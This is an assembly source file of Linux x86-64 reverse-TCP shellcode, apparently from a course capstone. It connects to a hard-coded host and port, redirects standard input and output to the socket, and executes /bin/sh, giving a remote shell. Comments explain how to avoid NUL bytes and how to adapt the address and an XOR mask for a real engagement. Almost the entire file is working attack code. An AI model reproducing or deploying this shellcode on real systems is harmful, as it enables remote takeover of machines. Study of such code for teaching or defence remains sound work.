; reverse_tcp.asm — connect-back-to-attacker shellcode.
;
; Build:   nasm -f bin reverse_tcp.asm -o reverse_tcp.bin
;
; What it does (in pseudo-C):
;   fd = socket(AF_INET, SOCK_STREAM, 0)
;   connect(fd, &{AF_INET, htons(4444), 8.8.8.8}, 16)
;   dup2(fd, 0); dup2(fd, 1); dup2(fd, 2)
;   execve("/bin/sh", NULL, NULL)
;
; The destination address is hard-coded at 8.8.8.8:4444 — chosen
; because every byte of the IPv4 address is 0x08 (no NUL bytes when
; embedded in the sockaddr literal). For an actual engagement you'd
; pick the attacker's address and apply an XOR mask to clean NUL
; bytes; we keep it simple here.
;
; NOT EXECUTED BY THE TEST SUITE — it'd try to connect to 8.8.8.8:4444,
; which is not what we want. The capstone's test.sh only verifies the
; assembled .bin has no NUL bytes and the right shape.
;
; Linux x86-64 syscall reference:
;   socket(2)   = 41,   args: AF_INET=2, SOCK_STREAM=1, protocol=0
;   connect(42), args: sockfd, sockaddr*, addrlen=16
;   dup2(33),    args: oldfd, newfd
;   execve(59),  args: path, argv, envp
;
; sockaddr_in:
;   sin_family  : u16  = AF_INET (= 2)
;   sin_port    : u16  = htons(port)
;   sin_addr    : u32  = htonl(ip)
;   sin_zero    : 8 bytes
;
; We build the sockaddr_in on the stack. NULs in the structure would
; be a problem in the *embedded literal*, but the bytes are computed
; at runtime via arithmetic and pushes, so that's fine.

bits 64
org 0

; ---- socket(AF_INET=2, SOCK_STREAM=1, 0) ---------------------------
    push  41
    pop   rax                           ; rax = 41 = SYS_SOCKET
    push  2
    pop   rdi                           ; rdi = AF_INET
    push  1
    pop   rsi                           ; rsi = SOCK_STREAM
    cdq                                 ; rdx = 0 (protocol)  -- cdq sign-extends eax(<2^31)
    syscall
    xchg  edi, eax                      ; save fd in edi (will be reused for dup2/connect)

; ---- build sockaddr_in on the stack ---------------------------------
;   high 8 bytes: sin_zero (we don't push them — connect doesn't care
;                 about the trailing zeros as long as addrlen=16)
;   8.8.8.8 = 0x08080808 (network order = 0x08080808 too, palindrome)
;   port 4444 = 0x115C, htons = 0x5C11
;   AF_INET = 0x0002
;
; Packed: high to low (push high last)
;   [sin_addr=0x08080808 | sin_port=0x5C11 | sin_family=0x0002]
; That's 8 bytes total for one push: 0x080808085C110002
;
; That qword: 08 08 08 08 5C 11 00 02 — bytes include a 00! Bad.
;
; Workaround: load 0x080808085C112002 (note 0x2002 instead of 0x0002),
; push it, then ZERO the family-high byte on the stack with a single
; `sub byte [rsp+1], 0x20`. We don't use `sub ax, 0x2000` because
; that instruction itself contains the bytes 00 20.

    mov   rax, 0x080808085C112002       ; 10 bytes, all nonzero
    push  rax                           ; sockaddr_in low qword on stack
    sub   byte [rsp + 1], 0x20          ; fix sin_family high byte to 0x00
    mov   rsi, rsp                      ; rsi = &sockaddr_in

; ---- connect(fd, &sockaddr_in, 16) ----------------------------------
    push  42
    pop   rax                           ; rax = 42 = SYS_CONNECT
    push  16
    pop   rdx                           ; rdx = addrlen
    syscall

; ---- dup2(fd, 0/1/2) ------------------------------------------------
; We kept fd in edi (zero-extended into rdi). dup2 syscall expects
; oldfd in rdi and newfd in rsi. Set rsi to 2, then loop downward to 0.
    push  2
    pop   rsi
.dup_loop:
    push  33
    pop   rax                           ; rax = 33 = SYS_DUP2
    syscall
    dec   esi
    jns   .dup_loop                     ; loop while esi >= 0

; ---- execve("/bin/sh", NULL, NULL) ----------------------------------
    xor   eax, eax
    push  rax
    mov   rbx, 0x68732f6e69622f2f
    push  rbx
    mov   rdi, rsp
    xor   esi, esi
    xor   edx, edx
    mov   al, 59
    syscall
